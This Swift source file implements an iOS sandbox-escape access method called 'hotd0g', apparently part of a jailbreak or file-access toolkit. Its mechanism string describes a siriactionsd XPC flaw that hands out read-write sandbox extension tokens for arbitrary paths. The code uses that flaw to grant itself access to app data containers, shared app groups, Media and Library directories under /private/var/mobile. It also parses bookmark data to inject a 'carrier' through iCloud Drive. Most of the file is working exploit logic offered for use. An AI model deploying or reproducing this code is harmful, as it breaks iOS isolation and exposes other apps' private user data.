import Foundation

struct HotdogMethod: AccessMethod {
    let id = "hotd0g"
    let name = "hotd0g"
    let credit = "lostfnm (Simon Munch)"
    let sourceURL = "https://github.com/lostfnm/hotd0g"

    let supportedVersions: [ClosedRange<IOSVersion>] = [
        IOSVersion(15, 0, 0)...IOSVersion(27, 3, 0)
    ]

    let requiredEntitlements: [String] = []

    let mechanism =
        "siriactionsd XPC sandbox escape: resolveBookmarkData via " +
        "com.apple.siri.VoiceShortcuts.xpc skips VCAccessSpecifier check, " +
        "returning read-write sandbox extension tokens for arbitrary paths."

    let accessLevel: AccessLevel = .varMobile

    private static let photoPaths: [String] = [
        "/private/var/mobile/Containers/Data/Application",
        "/private/var/mobile/Containers/Shared/AppGroup",
        "/private/var/mobile/Containers/Data/PluginKitPlugin",
        "/private/var/mobile/Media"
    ]

    private static let fidPaths: [String] = [
        "/private/var/mobile/Library"
    ]

    func activate() throws -> FileHandle {
        let version = IOSVersion.current()
        guard supports(version) else {
            throw AccessError.unsupportedVersion(version)
        }

        guard let connectResult = hd_connect(),
              (connectResult["ok"] as? Bool) == true else {
            let error = (hd_connect()?["error"] as? String) ?? "connection failed"
            throw AccessError.activationFailed("hotd0g: \(error)")
        }

        if tryGrants() > 0 { return PosixFileHandle() }

        if !hd_carrier_ready(), bootstrapCarrier(version: version) {
            if tryGrants() > 0 { return PosixFileHandle() }
        }

        throw AccessError.activationFailed(
            "hotd0g: carrier bootstrap failed (iCloud Drive or worse_query required)")
    }

    private func tryGrants() -> Int {
        var granted = 0
        for path in Self.photoPaths {
            if let result = hd_photos_grant(path),
               (result["ok"] as? Bool) == true {
                granted += 1
            }
        }
        for path in Self.fidPaths {
            if let result = hd_fid_grant(path),
               (result["ok"] as? Bool) == true {
                granted += 1
            }
        }
        return granted
    }

    private func bootstrapCarrier(version: IOSVersion) -> Bool {
        let bootstrap = WorseQueryMethod()
        guard bootstrap.supports(version),
              let group = SigningIdentity.resolveAppGroup() else {
            return false
        }

        let mobileDocsPath = "/var/mobile/Library/Mobile Documents"
        let altFlags = version.major == 26
        let handle = worse_query(mobileDocsPath, group, altFlags, false)
        if handle < 0 {
            let flipped = !altFlags
            let retry = worse_query(mobileDocsPath, group, flipped, false)
            if retry < 0 { return false }
        }

        return buildAndInjectCarrier(mobileDocsBase: mobileDocsPath)
    }

    private func buildAndInjectCarrier(mobileDocsBase: String) -> Bool {
        let fm = FileManager.default
        let cloudDocs = mobileDocsBase + "/com~apple~CloudDocs"
        let candidates: [String]
        if fm.fileExists(atPath: cloudDocs) {
            candidates = [cloudDocs]
        } else {
            guard let entries = try? fm.contentsOfDirectory(atPath: mobileDocsBase) else {
                return false
            }
            candidates = entries
                .filter { !$0.hasPrefix(".") }
                .map { mobileDocsBase + "/" + $0 }
        }

        for path in candidates {
            let url = URL(fileURLWithPath: path)
            guard let bookmark = try? url.bookmarkData(
                options: [],
                includingResourceValuesForKeys: nil,
                relativeTo: nil
            ), !bookmark.isEmpty else { continue }

            guard let parsed = extractFPID(from: bookmark) else { continue }

            if hd_inject_carrier(bookmark, parsed.blob, parsed.domain) {
                return true
            }
        }
        return false
    }

    private struct CarrierInfo {
        let blob: String
        let domain: String
    }

    private func extractFPID(from bookmark: Data) -> CarrierInfo? {
        guard bookmark.count > 16 else { return nil }
        let hdr = bookmark.readLE32(at: 12)
        guard hdr > 0, hdr < bookmark.count else { return nil }

        let key: UInt32 = 0x2070
        guard let recordOffset = findKeyOffset(in: bookmark, header: Int(hdr), key: key) else {
            return nil
        }

        let base = Int(hdr) + recordOffset
        guard base + 8 < bookmark.count else { return nil }
        let len = Int(bookmark.readLE32(at: base))
        guard base + 8 + len <= bookmark.count else { return nil }

        let recordData = bookmark.subdata(in: (base + 8)..<(base + 8 + len))
        guard let fpid = String(data: recordData, encoding: .utf8) else { return nil }
        let parts = fpid.components(separatedBy: "/")
        guard parts.count >= 4 else { return nil }

        return CarrierInfo(blob: parts[1], domain: parts[3])
    }

    private func findKeyOffset(in data: Data, header: Int, key: UInt32) -> Int? {
        var tocOff = Int(data.readLE32(at: header))
        var chain = 0
        while tocOff != 0, chain < 8 {
            let t = header + tocOff
            guard t + 20 < data.count else { return nil }
            let count = Int(data.readLE32(at: t + 16))
            let next = Int(data.readLE32(at: t + 12))
            guard count <= 256 else { return nil }
            for i in 0..<count {
                let e = t + 20 + i * 12
                guard e + 8 < data.count else { return nil }
                let k = data.readLE32(at: e)
                let o = Int(data.readLE32(at: e + 4))
                if k == key { return o }
            }
            tocOff = next
            chain += 1
        }
        return nil
    }
}

private extension Data {
    func readLE32(at offset: Int) -> UInt32 {
        guard offset + 4 <= count else { return 0 }
        var value: UInt32 = 0
        _ = withUnsafeBytes { ptr in
            memcpy(&value, ptr.baseAddress!.advanced(by: offset), 4)
        }
        return UInt32(littleEndian: value)
    }
}
